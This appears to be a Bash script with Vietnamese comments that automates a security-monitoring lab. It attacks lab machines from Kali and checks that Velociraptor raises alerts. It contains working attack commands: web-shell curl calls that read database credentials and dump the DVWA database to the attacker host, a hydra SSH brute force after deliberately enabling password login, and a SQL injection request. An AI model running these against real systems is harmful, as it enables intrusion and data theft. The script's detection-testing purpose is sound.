#!/usr/bin/env bash
# Phase 9 (buổi 2) - KB5 (database) + KB6 (SSH brute force). Dòng thời gian liên máy WEB01 -> DB01;
# cảnh báo brute force từ artifact có sẵn. Kết quả ghi evidence/KB5/, evidence/KB6/. Chạy trên WSL
# khi buổi 2 đã bật (FW01, VR-SRV, WEB01, DB01, Kali) và Phase 8 đã upload web shell (KB5 bước 1-3).
#   ./t91_kb56.sh prep-db            T9.1: cài mariadb-client cho WEB01, bật MariaDBEvents, thử AuthFail
#   ./t91_kb56.sh kb5 [IP_KALI]      T9.2, T9.3: đọc config + sai mật khẩu + dump qua web shell, đếm SQL_NO_CACHE
#   ./t91_kb56.sh timeline           T9.4: dòng thời gian liên máy bằng chain()
#   ./t91_kb56.sh prep-ssh [IP_KALI] T9.5: auth.log ISO, bật PasswordAuth, tạo velotest, SSHBruteforce, DNAT22
#   ./t91_kb56.sh kb6 [IP_KALI]      T9.6: hydra brute force, nhận cảnh báo SSHBruteforce
#   ./t91_kb56.sh investigate        T9.7: Linux.Syslog.SSHLogin GROUP BY, đóng DNAT22
#   ./t91_kb56.sh negative [IP_KALI] V9.2: wordlist ngắn hơn ngưỡng -> không có cảnh báo (trước investigate)
#   ./t91_kb56.sh check [IP_KALI]    V9.1-V9.3
#   ./t91_kb56.sh cleanup [IP_KALI]  xoá velotest, đóng DNAT22, trả PasswordAuth, gỡ monitoring
# Thứ tự KB5: prep-db -> kb5 -> timeline. KB6: prep-ssh -> kb6 -> (negative) -> investigate.
set -euo pipefail
. "$(dirname "$0")/lib.sh"

KB5OUT="$PROJECT_DIR/evidence/KB5"; mkdir -p "$KB5OUT"
KB6OUT="$PROJECT_DIR/evidence/KB6"; mkdir -p "$KB6OUT"
KB4OUT="$PROJECT_DIR/evidence/KB4"
STAMP=$(date +%Y%m%d-%H%M%S)
SECRETS="$BUILD_DIR/secrets.env"
MARIADB=Custom.Velolab.Linux.MariaDBEvents
APACHE=Custom.Velolab.Linux.ApacheEvents
EXEC=Custom.Velolab.Linux.WebShellExec
SSHBF=Linux.Events.SSHBruteforce
SSHLOGIN=Linux.Syslog.SSHLogin
DISCORD=Custom.Velolab.Alert.Discord
WEB01=$(client_of web01); [ -n "$WEB01" ] || die "Chưa thấy client web01"
DB01C=$(client_of db01); [ -n "$DB01C" ] || die "Chưa thấy client db01"
KALI=""
TMP_SSH22_TAG="velolab-tmp-ssh22"
# mẫu grok ISO cho auth.log định dạng 2026-11-16T05:03:09+00:00 (T2.5: mẫu mặc định SYSLOGTIMESTAMP ra {})
SSHGROK_BF='%{TIMESTAMP_ISO8601:timestamp} (?:%{SYSLOGFACILITY} )?%{SYSLOGHOST:logsource} %{SYSLOGPROG}: %{DATA:event} %{DATA:method} for (invalid user )?%{DATA:user} from %{IPORHOST:ip} port %{NUMBER:port} ssh2(: %{GREEDYDATA:system.auth.ssh.signature})?'
SSHGROK_LOGIN='%{TIMESTAMP_ISO8601:Timestamp} (?:%{SYSLOGFACILITY} )?%{SYSLOGHOST:logsource} %{SYSLOGPROG}: %{DATA:event} %{DATA:method} for (invalid user )?%{DATA:user} from %{IPORHOST:ip} port %{NUMBER:port} ssh2(: %{GREEDYDATA:system.auth.ssh.signature})?'

# shellcheck disable=SC1090
. "$SECRETS"
[ -n "${DVWA_DB_PASS:-}" ] || die "Chưa có DVWA_DB_PASS trong $SECRETS (chạy ./t71_linux.sh db trước)"
# che mật khẩu database trong mọi output ghi ra evidence (không in mật khẩu vào tài liệu)
redact() { sed "s/$DVWA_DB_PASS/***REDACTED***/g"; }

srv_now() { vql "SELECT now() AS N FROM scope()" | tr -dc 0-9; }

kali_set() {
    KALI="${1:-$(kali_ip)}"
    [[ "$KALI" =~ ^[0-9]+(\.[0-9]+){3}$ ]] || die "IP Kali không hợp lệ: '$KALI'"
    export KALI_IP="$KALI"
    say "Kali (tấn công): $KALI"
    ssh_kali true 2>/dev/null || die "Chưa SSH được tới $KALI_USER@$KALI bằng khoá lab"
}

need_alert_on() {
    local m; m=$(vql "SELECT get_server_monitoring().artifacts AS A FROM scope()")
    grep -q "\"$DISCORD\"" <<<"$m" || die "$DISCORD chưa bật (chạy ./t16_discord.sh)"
    grep -q '"Custom.Velolab.LatencyLog"' <<<"$m" && die "LatencyLog còn bật: ./t31_kb3.sh restore trước" || true
}

# Gỡ rồi bật lại Alert.Discord: watch_monitoring của nó chỉ bám tập artifact đang theo dõi lúc
# query khởi động, nên sau khi bật một artifact CLIENT_EVENT MỚI phải cut_queue để nó re-subscribe
# (đo 2026-11-16: không cut_queue thì MariaDBEvents/WebShellExec có hàng trong source nhưng không
# tới Discord). Cũng xả hàng đợi tồn đọng.
cut_queue() {
    say "cut_queue: rm+add $DISCORD để re-subscribe watch_monitoring"
    vql "SELECT rm_server_monitoring(artifact='$DISCORD') FROM scope()" >/dev/null
    sleep 5
    vql "SELECT add_server_monitoring(artifact='$DISCORD') FROM scope()" >/dev/null
    sleep 8
}

label_specs() { # $1 label
    vql "SELECT _value.label AS Label, _value.artifacts.specs AS Specs
         FROM foreach(row=get_client_monitoring().label_events) WHERE Label = '$1'"
}

collect_rows() { # $1 client, $2 artifact, $3 env dict
    local cid="$1" art="$2" env="$3" f st
    f=$(vql "SELECT collect_client(client_id='$cid', artifacts='$art', env=$env).flow_id AS F FROM scope()" | flow_of)
    st=$(wait_flow "$cid" "$f" 300)
    echo "# $art trên $cid, flow $f, $st"
    vql "SELECT * FROM source(client_id='$cid', flow_id='$f', artifact='$art')"
}

# $1 giây bắt đầu, $2 Src, $3 client id, $4 tối đa giây: chờ hàng Discord, in số hàng
wait_discord() {
    local n=0 i
    for i in $(seq $(( $4 / 10 ))); do
        n=$(vql "SELECT _ts FROM source(artifact='$DISCORD', start_time=$1, end_time=now()+120)
                 WHERE Src = '$2' AND ClientId = '$3'" | grep -c . || true)
        [ "$n" -gt 0 ] && { sleep 10; break; }
        sleep 10
    done
    vql "SELECT _ts FROM source(artifact='$DISCORD', start_time=$1, end_time=now()+120)
         WHERE Src = '$2' AND ClientId = '$3'" | grep -c . || true
}

# ---- apt mariadb-client cho WEB01 (qua luật tạm của t71_linux.sh) ----
web01_install_mariadb_client() {
    local rc=0
    if ssh_lab web01 "command -v mariadb-dump >/dev/null && command -v mariadb >/dev/null"; then
        ok "WEB01 đã có mariadb + mariadb-dump"
        return 0
    fi
    say "WEB01 chưa có mariadb client — cài mariadb-client (mở tạm đường apt qua FW01)"
    "$INFRA_DIR/t71_linux.sh" apt-open web01
    ssh_lab web01 "sudo DEBIAN_FRONTEND=noninteractive apt-get install -y --no-remove mariadb-client" || rc=$?
    "$INFRA_DIR/t71_linux.sh" apt-close || warn "Không đóng được luật tạm, chạy ./t71_linux.sh apt-close"
    [ "$rc" = 0 ] || die "Cài mariadb-client trên WEB01 lỗi (rc=$rc)"
    ssh_lab web01 "which mariadb mariadb-dump" || die "Vẫn thiếu mariadb/mariadb-dump sau khi cài"
}

# ---- DNAT WAN:22 -> WEB01:22 tạm trên FW01 (KB6, đóng ở T9.7) ----
dnat22_open() {
    [ -f "$BUILD_DIR/t02/ifaces.env" ] || die "Chưa có ifaces.env"
    # shellcheck disable=SC1090
    . "$BUILD_DIR/t02/ifaces.env"
    say "FW01: mở tạm DNAT WAN:22 -> $IP_WEB01:22 (card WAN $IF_wan, DMZ $IF_dmz)"
    ssh_fw01 "sudo bash -s" <<SH
set -e
nft list chain inet velolab prerouting | grep -q '$TMP_SSH22_TAG' || \
  nft add rule inet velolab prerouting iifname "$IF_wan" tcp dport 22 dnat ip to $IP_WEB01:22 comment "$TMP_SSH22_TAG"
nft list chain inet velolab forward | grep -q '$TMP_SSH22_TAG' || \
  nft insert rule inet velolab forward iifname "$IF_wan" oifname "$IF_dmz" ip daddr $IP_WEB01 tcp dport 22 ct status dnat accept comment "$TMP_SSH22_TAG"
nft -a list chain inet velolab prerouting | grep '$TMP_SSH22_TAG'
nft -a list chain inet velolab forward | grep '$TMP_SSH22_TAG'
SH
}
dnat22_close() {
    say "FW01: xoá luật tạm DNAT:22 ($TMP_SSH22_TAG)"
    ssh_fw01 "sudo bash -s" <<SH
set -e
for ch in prerouting forward; do
  for h in \$(nft -a list chain inet velolab \$ch | grep '$TMP_SSH22_TAG' | sed 's/.*# handle //'); do
    nft delete rule inet velolab \$ch handle \$h
  done
done
n=\$(nft -a list ruleset | grep -c '$TMP_SSH22_TAG' || true)
echo "con lai \$n luat DNAT:22 tam"
[ "\$n" = 0 ]
SH
    ok "Không còn luật DNAT:22 tạm trên FW01"
}

case "${1:-}" in
    prep-db)
        need_alert_on
        web01_install_mariadb_client
        say "T9.1: bật $MARIADB cho Linux-DB"
        vql "SELECT rm_client_monitoring(artifact='$MARIADB', label='Linux-DB') FROM scope()" >/dev/null 2>&1 || true
        vql "SELECT add_client_monitoring(artifact='$MARIADB', label='Linux-DB') FROM scope()" >/dev/null
        s=$(label_specs Linux-DB); echo "$s" | tee "$KB5OUT/T9.1-event-table-$STAMP.txt"
        grep -q "\"artifact\":\"$MARIADB\"" <<<"$s" || die "Linux-DB chưa có $MARIADB"
        cut_queue   # để Alert.Discord re-subscribe watch_monitoring(MariaDBEvents)
        say "Chờ DB01 nhận event table (35s) rồi thử một lần đăng nhập sai từ WEB01"
        sleep 35
        start=$(srv_now)
        ssh_lab web01 "mariadb -h $IP_DB01 -u dvwa -pwrong -e 'select 1' 2>&1 | head -2" | tee "$KB5OUT/T9.1-authfail-try-$STAMP.txt" || true
        # CLIENT_EVENT (watch_syslog) gom lô mới đẩy lên, có khi tới ~100s mới tới Discord
        n=$(wait_discord "$start" MariaDB "$DB01C" 160)
        { echo "# hàng MariaDB ở Discord (AuthFail) kể từ $start"
          VQL_FORMAT=csv vql "SELECT Src, Level, What, Tc FROM source(artifact='$DISCORD', start_time=$start, end_time=now()+120)
             WHERE ClientId = '$DB01C' AND Src = 'MariaDB'"; } | tee -a "$KB5OUT/T9.1-authfail-try-$STAMP.txt"
        [ "${n:-0}" -gt 0 ] && ok "Có $n tin [AuthFail][MariaDB] -> $KB5OUT/T9.1-authfail-try-$STAMP.txt" \
            || warn "Chưa có AuthFail: kiểm general log DB01 và luật MariaDBEvents"
        ;;

    kb5)
        kali_set "${2:-}"
        need_alert_on
        ssh_lab web01 "test -f /var/www/html/dvwa/hackable/uploads/avatar.php" \
            || die "Chưa có web shell trên WEB01 (chạy ./t81_kb4.sh attack trước)"
        base="http://$FW01_WAN_IP/dvwa/hackable/uploads/avatar.php"
        start=$(srv_now); echo "$start" > "$KB5OUT/.kb5_start"
        say "T9.2 bước 1: đọc config DVWA qua web shell (lấy mật khẩu database — che khi ghi evidence)"
        cfg=$(ssh_kali "curl -s -G '$base' --data-urlencode 'c=cat /var/www/html/dvwa/config/config.inc.php'" || true)
        { echo "# config.inc.php đọc qua web shell (dòng mật khẩu đã che):"
          echo "$cfg" | grep -E "db_server|db_user|db_database|db_password" | redact; } | tee "$KB5OUT/T9.2-read-config-$STAMP.txt"
        grep -q "db_password" <<<"$cfg" && ok "Web shell đọc được config (có dòng db_password)" \
            || warn "Không đọc được config qua web shell (cwd/đường dẫn?), xem $KB5OUT/T9.2-read-config-$STAMP.txt"
        say "T9.2 bước 2: thử mật khẩu sai qua web shell (tạo dấu Access denied trên DB01)"
        ssh_kali "curl -s -G '$base' --data-urlencode 'c=mariadb -h $IP_DB01 -u dvwa -pwrong -e select 1' 2>&1 | head -3" \
            | tee -a "$KB5OUT/T9.2-read-config-$STAMP.txt" || true
        say "T9.2 bước 3: dump database qua web shell bằng mật khẩu thật (từ secrets.env, không in ra)"
        ssh_kali "curl -s -G '$base' --data-urlencode 'c=mariadb-dump -h $IP_DB01 -u dvwa -p$DVWA_DB_PASS dvwa' -o /tmp/dump.sql; ls -l /tmp/dump.sql; echo '--- head -3 (dòng đầu là chú thích của mariadb-dump nếu dump được):'; head -3 /tmp/dump.sql" \
            | redact | tee "$KB5OUT/T9.2-dump-$STAMP.txt"
        dsize=$(ssh_kali "stat -c %s /tmp/dump.sql 2>/dev/null || echo 0")
        head1=$(ssh_kali "head -c 120 /tmp/dump.sql 2>/dev/null" | redact)
        if [ "${dsize:-0}" -gt 0 ] && grep -qiE 'mariadb dump|mysql dump|-- Host' <<<"$head1"; then
            ok "dump.sql có $dsize byte, dòng đầu là chú thích công cụ dump (dump thành công)"
        else
            warn "dump.sql $dsize byte, đầu file: $head1 (nhánh hỏng: FW chặn 3306 / user dvwa không được phép / sai mật khẩu)"
        fi
        say "T9.3: đếm dấu SQL_NO_CACHE trong general log DB01"
        cnt=$(ssh_lab db01 "sudo grep -c SQL_NO_CACHE /var/log/mysql/mysql.log 2>/dev/null" | tr -dc 0-9 || echo 0)
        { echo "# sudo grep -c SQL_NO_CACHE /var/log/mysql/mysql.log = ${cnt:-0}"
          echo "# vài dòng dump-ish trong general log (để chọn mẫu nếu count=0):"
          ssh_lab db01 "sudo grep -iE 'SQL_NO_CACHE|mariadb-dump|FLUSH TABLES|SHOW CREATE' /var/log/mysql/mysql.log 2>/dev/null | tail -8"; } \
            | tee "$KB5OUT/T9.3-sqlnocache-$STAMP.txt"
        if [ "${cnt:-0}" != 0 ]; then
            ok "SQL_NO_CACHE xuất hiện $cnt lần: luật DumpTool khớp được general log"
        else
            warn "SQL_NO_CACHE = 0: bản mariadb-dump của lab không chèn chuỗi này. Đổi luật DumpTool sang mẫu đọc được (xem T9.3 evidence) và ghi vào design.md §4.5"
        fi
        say "Chờ cảnh báo WebShellExec (WEB01) và MariaDB (DB01) tới Discord"
        wait_discord "$start" WebShellExec "$WEB01" 90 >/dev/null
        { echo "# hàng Discord WEB01 + DB01 kể từ $start"
          VQL_FORMAT=csv vql "SELECT Src, Level, What, Tc, ClientId FROM source(artifact='$DISCORD', start_time=$start, end_time=now()+120)
             WHERE ClientId = '$WEB01' OR ClientId = '$DB01C'" | redact; } | tee "$KB5OUT/T9.2-discord-$STAMP.txt"
        ;;

    timeline)
        say "T9.4: dòng thời gian liên máy WEB01 -> DB01 bằng chain()"
        s=$(cat "$KB4OUT/.kb4_t0" 2>/dev/null || true); [ -n "$s" ] || s=$(cat "$KB5OUT/.kb5_start" 2>/dev/null || true)
        [ -n "$s" ] || s=$(( $(srv_now) - 3600 ))
        e=$(( $(srv_now) + 60 ))
        say "Cửa sổ thời gian: $s -> $e (giờ server)"
        VQL_FORMAT=csv vql "SELECT * FROM chain(
            web={ SELECT Tc AS Time, 'WEB01 apache' AS Host, Tag + ' ' + Request AS Event
                  FROM source(artifact='$APACHE', client_id='$WEB01', start_time=$s, end_time=$e)
                  WHERE Tag = 'WebShellCall' OR Tag = 'Upload' },
            exec={ SELECT Tc AS Time, 'WEB01 auditd' AS Host, CmdLine AS Event
                   FROM source(artifact='$EXEC', client_id='$WEB01', start_time=$s, end_time=$e) },
            db={ SELECT Tc AS Time, 'DB01 mariadb' AS Host, Tag + ' ' + Line AS Event
                 FROM source(artifact='$MARIADB', client_id='$DB01C', start_time=$s, end_time=$e) })
          ORDER BY Time" | redact | tee "$KB5OUT/T9.4-timeline-$STAMP.csv"
        rows=$(grep -c . "$KB5OUT/T9.4-timeline-$STAMP.csv" || true)
        ok "Dòng thời gian $((rows-1)) sự kiện -> $KB5OUT/T9.4-timeline-$STAMP.csv (kiểm thứ tự WebShellCall -> cat -> AuthFail -> mariadb-dump -> DumpTool)"
        ;;

    prep-ssh)
        kali_set "${2:-}"
        need_alert_on
        F="$KB6OUT/T9.5-prep-$STAMP.txt"
        say "T9.5 điều kiện 1: định dạng thời gian auth.log của WEB01"
        ssh_lab web01 "sudo head -n 3 /var/log/auth.log" | tee "$F"
        if ssh_lab web01 "sudo head -n 1 /var/log/auth.log" | grep -qE '^[0-9]{4}-[0-9]{2}-[0-9]{2}T'; then
            ok "auth.log định dạng ISO -> dùng SSHGrok TIMESTAMP_ISO8601 (như T2.5 dự kiến)"
        else
            warn "auth.log KHÔNG phải ISO: kiểm lại mẫu SSHGrok trước khi tin kết quả"
        fi
        say "T9.5 điều kiện 2: bật PasswordAuthentication trên WEB01 (cấu hình sai có chủ đích cho KB6)"
        # sshd lấy giá trị ĐẦU tiên; cloud-init để sẵn 50-cloud-init.conf 'PasswordAuthentication no',
        # nên drop-in của mình phải sắp TRƯỚC (00-) để thắng.
        ssh_lab web01 "sudo rm -f /etc/ssh/sshd_config.d/60-velolab-kb6.conf
sudo tee /etc/ssh/sshd_config.d/00-velolab-kb6.conf >/dev/null <<'EOF'
# T9.5 (KB6) - bật tạm đăng nhập mật khẩu để mô phỏng cấu hình sai; gỡ ở cleanup.
# Đặt tên 00- để sắp trước 50-cloud-init.conf (sshd dùng giá trị đầu tiên).
PasswordAuthentication yes
KbdInteractiveAuthentication no
EOF
sudo systemctl reload ssh 2>/dev/null || sudo systemctl reload sshd
sudo sshd -T | grep -i passwordauthentication" | tee -a "$F"
        ssh_lab web01 "sudo sshd -T | grep -qi 'passwordauthentication yes'" \
            && ok "sshd: passwordauthentication yes" || die "Không bật được PasswordAuthentication"
        say "T9.5 điều kiện 3: tạo user velotest với mật khẩu yếu (trong wordlist nhỏ)"
        if [ -z "${VELOTEST_PASS:-}" ]; then
            VELOTEST_PASS="velolab$(shuf -i 100-999 -n1)"
            ( umask 077; printf 'VELOTEST_PASS=%q\n' "$VELOTEST_PASS" >> "$SECRETS" )
            say "Đã sinh mật khẩu velotest, ghi vào secrets.env"
        fi
        ssh_lab web01 "id velotest >/dev/null 2>&1 || sudo useradd -m -s /bin/bash velotest
echo 'velotest:$VELOTEST_PASS' | sudo chpasswd
echo '# velotest ready:'; id velotest" | tee -a "$F"
        say "Bật $SSHBF cho Linux-Web (SSHGrok ISO)"
        vql "SELECT rm_client_monitoring(artifact='$SSHBF', label='Linux-Web') FROM scope()" >/dev/null 2>&1 || true
        printf 'SELECT add_client_monitoring(artifact=%s, label=%s, parameters=dict(SSHGrok=%s)) FROM scope()' \
            "'$SSHBF'" "'Linux-Web'" "'''$SSHGROK_BF'''" | ssh_lab vr-srv "velociraptor --api_config /etc/velociraptor/api.config.yaml query --nobanner --format jsonl \"\$(cat)\"" >/dev/null
        s=$(label_specs Linux-Web); echo "$s" | grep -o "\"artifact\":\"$SSHBF\"" | head -1 | tee -a "$F"
        grep -q "\"artifact\":\"$SSHBF\"" <<<"$s" || die "Linux-Web chưa có $SSHBF"
        grep -q 'TIMESTAMP_ISO8601' <<<"$s" && ok "SSHBruteforce bật với SSHGrok ISO" || warn "SSHGrok chưa thấy ISO trong event table, kiểm lại"
        cut_queue   # để Alert.Discord re-subscribe watch_monitoring(SSHBruteforce)
        dnat22_open | tee -a "$F"
        say "Kiểm từ Kali: nc tới cổng 22 của FW01 WAN"
        ssh_kali "nc -zv -w 3 $FW01_WAN_IP 22 2>&1 | tail -2" | tee -a "$F"
        ssh_kali "nc -zv -w 3 $FW01_WAN_IP 22 2>&1 | grep -qiE 'succeeded|open'" \
            && ok "Kali -> $FW01_WAN_IP:22 mở (DNAT đã dẫn tới WEB01)" || warn "Kali chưa tới được cổng 22: kiểm DNAT/forward"
        ;;

    kb6)
        kali_set "${2:-}"
        need_alert_on
        [ -n "${VELOTEST_PASS:-}" ] || die "Chưa có VELOTEST_PASS (chạy prep-ssh trước)"
        F="$KB6OUT/T9.6-hydra-$STAMP.txt"
        say "T9.6: wordlist nhỏ (5 sai + mật khẩu đúng ở cuối), hydra brute force velotest"
        ssh_kali "printf '%s\n' 123456 password admin letmein qwerty '$VELOTEST_PASS' > /tmp/wordlist.txt; wc -l /tmp/wordlist.txt"
        start=$(srv_now)
        ssh_kali "hydra -l velotest -P /tmp/wordlist.txt -t 4 -f ssh://$FW01_WAN_IP 2>&1 | grep -iE 'login:|valid pass|host:|target' | head" \
            | tee "$F"
        grep -qi 'login: velotest' "$F" && ok "hydra tìm được mật khẩu đúng của velotest" || warn "hydra chưa in mật khẩu: xem $F"
        say "Chờ cảnh báo SSHBruteforce tới Discord (tối đa 3 phút)"
        n=$(wait_discord "$start" SSHBruteforce "$WEB01" 180)
        { echo "# hàng Discord SSHBruteforce của WEB01 kể từ $start"
          VQL_FORMAT=csv vql "SELECT Src, Level, What, Tc FROM source(artifact='$DISCORD', start_time=$start, end_time=now()+120)
             WHERE ClientId = '$WEB01' AND Src = 'SSHBruteforce'"
          echo "# cột thật của $SSHBF (đọc trước khi tin nhánh ssh của 4.6):"
          vql "SELECT * FROM source(artifact='$SSHBF', client_id='$WEB01', start_time=$start, end_time=now()+120) LIMIT 1"
        } | tee -a "$F"
        [ "${n:-0}" -gt 0 ] && ok "Có $n tin [SSHBruteforce] -> $F" \
            || warn "Chưa có SSHBruteforce sau 3 phút: kiểm điều kiện 1 (grok ISO) và 2 (passwordauth) ở prep-ssh"
        ;;

    negative)
        kali_set "${2:-}"
        F="$KB6OUT/V9.2-negative-$STAMP.txt"
        # SSHBruteforce đếm MỌI lần sai của user còn trong cache; velotest đã dính >2 lần sai ở kb6,
        # nên muốn thử đúng ngưỡng phải dùng user MỚI (cache 0 lần sai): 1 sai < MinimumFailedLogins(2).
        say "V9.2: user mới velotest2, wordlist 1 sai + đúng (1 lần sai < ngưỡng 2) -> không có cảnh báo"
        p2="veloneg$(shuf -i 100-999 -n1)"
        ssh_lab web01 "id velotest2 >/dev/null 2>&1 || sudo useradd -m -s /bin/bash velotest2; echo \"velotest2:$p2\" | sudo chpasswd; id velotest2" | tee "$F"
        ssh_kali "printf '%s\n' nope123 '$p2' > /tmp/wl_short.txt; wc -l /tmp/wl_short.txt"
        start=$(srv_now)
        ssh_kali "hydra -l velotest2 -P /tmp/wl_short.txt -t 1 -f ssh://$FW01_WAN_IP 2>&1 | grep -iE 'login:|valid pass' | head" | tee -a "$F"
        say "Chờ 100s rồi đếm hàng SSHBruteforce mang 'velotest2' (mong đợi 0)"
        sleep 100
        n=$(vql "SELECT What FROM source(artifact='$DISCORD', start_time=$start, end_time=now()+120)
                 WHERE ClientId = '$WEB01' AND Src = 'SSHBruteforce' AND What =~ 'velotest2'" | grep -c . || true)
        echo "# hàng SSHBruteforce mang velotest2 = $n (mong đợi 0)" | tee -a "$F"
        ssh_lab web01 "sudo userdel -r velotest2 2>/dev/null" || true
        [ "${n:-0}" = 0 ] && ok "V9.2: không có cảnh báo khi số lần sai (1) <= ngưỡng (2)" || warn "V9.2: có $n cảnh báo cho velotest2 — kiểm MinimumFailedLogins"
        ;;

    investigate)
        F="$KB6OUT/T9.7-sshlogin-$STAMP.txt"
        say "T9.7: điều tra ngược bằng $SSHLOGIN (SSHGrok ISO), GROUP BY IP, Result"
        f=$(printf 'SELECT collect_client(client_id=%s, artifacts=%s, env=dict(SSHGrok=%s)).flow_id AS F FROM scope()' \
            "'$WEB01'" "'$SSHLOGIN'" "'''$SSHGROK_LOGIN'''" \
            | ssh_lab vr-srv "velociraptor --api_config /etc/velociraptor/api.config.yaml query --nobanner --format jsonl \"\$(cat)\"" | flow_of)
        [ -n "$f" ] || die "Không tạo được flow $SSHLOGIN"
        st=$(wait_flow "$WEB01" "$f" 180)
        { echo "# $SSHLOGIN flow $f, $st"
          echo "# GROUP BY IP, Result (các hàng Failed và một hàng Accepted từ IP Kali):"
          VQL_FORMAT=csv vql "SELECT IP, Result, count() AS N FROM source(client_id='$WEB01', flow_id='$f', artifact='$SSHLOGIN')
             WHERE AttemptedUser = 'velotest' GROUP BY IP, Result ORDER BY Result"
          echo "# vài hàng thô:"
          VQL_FORMAT=csv vql "SELECT Time, IP, Result, Method, AttemptedUser FROM source(client_id='$WEB01', flow_id='$f', artifact='$SSHLOGIN')
             WHERE AttemptedUser = 'velotest' LIMIT 12"
        } | tee "$F"
        grep -qi 'Accepted' "$F" && grep -qi 'Failed' "$F" && ok "Có hàng Failed và Accepted cho velotest -> $F" \
            || warn "Thiếu Failed hoặc Accepted: kiểm SSHGrok ISO và auth.log"
        dnat22_close
        say "Kiểm từ Kali: cổng 22 đã đóng"
        kali_set "${2:-}" 2>/dev/null || KALI=$(kali_ip 2>/dev/null || true)
        if [ -n "$KALI" ]; then
            export KALI_IP="$KALI"
            ssh_kali "nc -zv -w 3 $FW01_WAN_IP 22 2>&1 | tail -1" | tee -a "$F" || true
            ssh_kali "nc -zv -w 3 $FW01_WAN_IP 22 2>&1 | grep -qiE 'succeeded|open'" \
                && warn "Cổng 22 vẫn mở sau khi đóng DNAT?" || ok "Kali không tới được cổng 22 nữa (DNAT đã đóng)"
        fi
        ;;

    check)
        kali_set "${2:-}"
        F="$KB6OUT/V9-check-$STAMP.txt"
        say "V9.3 (hồi quy): một request union+select từ Kali vẫn ra hàng ApacheEvents"
        start=$(srv_now)
        ssh_kali "curl -s -o /dev/null -w 'union-select http=%{http_code}\n' -G 'http://$FW01_WAN_IP/dvwa/' --data-urlencode 'id=1 union select 1,2'" | tee "$F"
        say "Chờ hàng ApacheEvents SQLi (watch_syslog + gom lô, tối đa 100s)"
        n=0
        for i in $(seq 10); do
            n=$(vql "SELECT _ts FROM source(artifact='$APACHE', client_id='$WEB01', start_time=$start, end_time=now()+60)
                     WHERE Tag = 'SQLi'" | grep -c . || true)
            [ "${n:-0}" -ge 1 ] && break
            sleep 10
        done
        echo "# hàng ApacheEvents SQLi sau request = $n (mong đợi >=1)" | tee -a "$F"
        [ "${n:-0}" -ge 1 ] && ok "V9.3: đường Apache còn bắt SQLi" || warn "V9.3: không bắt được, kiểm ApacheEvents còn bật không"
        ;;

    cleanup)
        kali_set "${2:-}" 2>/dev/null || KALI=""
        say "Dọn KB5/KB6: xoá velotest, đóng DNAT22, trả PasswordAuth, gỡ MariaDBEvents + SSHBruteforce"
        { dnat22_close 2>&1 || true
          ssh_lab web01 "sudo userdel -r velotest 2>/dev/null; sudo rm -f /etc/ssh/sshd_config.d/00-velolab-kb6.conf /etc/ssh/sshd_config.d/60-velolab-kb6.conf; sudo systemctl reload ssh 2>/dev/null || sudo systemctl reload sshd; sudo sshd -T | grep -i passwordauthentication"
          vql "SELECT rm_client_monitoring(artifact='$MARIADB', label='Linux-DB') FROM scope()"
          vql "SELECT rm_client_monitoring(artifact='$SSHBF', label='Linux-Web') FROM scope()"
          ssh_kali "rm -f /tmp/dump.sql /tmp/wordlist.txt /tmp/wl_short.txt" 2>/dev/null || true
        } | redact | tee "$KB6OUT/cleanup-$STAMP.txt"
        ok "Dọn xong (web shell của KB4 do ./t81_kb4.sh cleanup xoá riêng)"
        ;;

    *) sed -n '2,24p' "$0"; exit 2 ;;
esac
